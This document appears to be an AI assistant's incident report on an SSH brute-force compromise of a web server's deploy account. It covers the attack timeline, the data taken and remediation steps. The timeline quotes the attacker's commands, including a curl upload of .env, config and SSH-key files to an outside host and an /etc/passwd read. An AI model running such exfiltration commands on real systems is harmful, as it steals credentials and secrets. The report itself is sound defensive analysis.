All 8 claims accepted. Here is the full incident report.

---

# Incident Report — web01 (Ubuntu 22.04 LTS)

## Executive Summary

The `deploy` service account on web01 was compromised via an automated SSH password brute-force attack from **198.51.100.147** on **April 13 at 02:13 UTC**. During a 24-minute session, the attacker performed reconnaissance, **exfiltrated application secrets and SSH keys** to their own server, and **attempted lateral movement** to an internal host (10.20.0.31). No persistence was established and no privilege escalation occurred.

## Attack Timeline

| Time (Apr 13) | Event | Evidence |
|---|---|---|
| 02:11:00 – 02:13:15 | 46 failed SSH password attempts against `deploy` from 198.51.100.147 (3-sec intervals, different source ports — automated tool) | auth.log lines 225–270 |
| 02:13:22 | **Successful password login** as `deploy` from 198.51.100.147 | auth.log line 271 |
| ~02:14–02:20 | Recon: `id`, `uname -a`, `cat /etc/passwd` | .bash_history lines 14–16 |
| ~02:20–02:30 | Read `/var/www/shop/.env`, then packaged `.env` + `config/` + `~/.ssh/` into `/tmp/.c.tgz` | .bash_history lines 18–19 |
| ~02:30 | **Exfiltrated** archive via `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` | .bash_history line 20 |
| ~02:31 | Deleted staging file: `rm -f /tmp/.c.tgz` | .bash_history line 21 |
| ~02:33 | **Lateral movement attempt**: `ssh deploy@10.20.0.31 'hostname; id'` using stolen ed25519 key | .bash_history line 23 |
| 02:37:42 | Session closed | auth.log line 275 |

## Findings

### CONFIRMED (verified independently)

1. **Initial access via SSH brute force** — 198.51.100.147 made 46 failed password attempts exclusively targeting the `deploy` account, then succeeded on attempt 47. The 3-second cadence and unique source ports per attempt confirm an automated attack tool.

2. **Account compromised: `deploy`** — Password authentication succeeded from the attacking IP. The `deploy` account had a guessable or weak password exposed to the internet.

3. **Data exfiltration occurred** — The attacker archived and uploaded three categories of sensitive data to `http://198.51.100.147:8000/u`:
   - `/var/www/shop/.env` — likely contains database credentials, API keys, app secrets
   - `/var/www/shop/config/` — application configuration directory
   - `/home/deploy/.ssh/` — the deploy account's SSH private key (id_ed25519) and known_hosts

4. **No privilege escalation** — The attacker operated entirely as `deploy`. All sudo activity in the log belongs to `alice` doing routine admin (apt-get update, reading nginx logs).

5. **No persistence established** — No cron jobs, systemd units, authorized_keys modifications, shell init backdoors, ld.so.preload changes, or new user accounts were created. The attacker's access depends on the password remaining unchanged.

6. **No new accounts created** — User management events are clean. The existing accounts (root, alice, bob, deploy) are all pre-existing.

### INFERENCE (high probability, not independently verifiable from web01 alone)

7. **Lateral movement attempt** — The attacker SSH'd to `10.20.0.31` as `deploy` with the stolen ed25519 key. Whether this succeeded requires examination of 10.20.0.31's logs.

## What Was Taken

| Data | Risk |
|---|---|
| `/var/www/shop/.env` | Database passwords, API keys, encryption secrets — **treat all application secrets as compromised** |
| `/var/www/shop/config/` | App configuration — may contain additional credentials or infrastructure details |
| `/home/deploy/.ssh/` (private key + known_hosts) | Enables the attacker to authenticate as `deploy` on any host that trusts this key — **the lateral movement attempt to 10.20.0.31 uses this** |

## Recommended Immediate Actions

1. **Rotate the `deploy` password** and enforce key-only authentication (disable `PasswordAuthentication` in sshd_config)
2. **Revoke and rotate deploy's SSH key pair** (`id_ed25519`) on all hosts that trust it
3. **Rotate all secrets** in `/var/www/shop/.env` (database passwords, API keys, etc.)
4. **Investigate 10.20.0.31** for signs of compromise from the lateral movement attempt
5. **Restrict SSH access** — consider firewall rules limiting SSH to internal IPs, or implement fail2ban
6. **Background scanning IPs** — 15 other IPs attempted single failed logins (oracle, admin, test, ubuntu, user) indicating the host is exposed to internet-wide scanning; these were opportunistic and did not succeed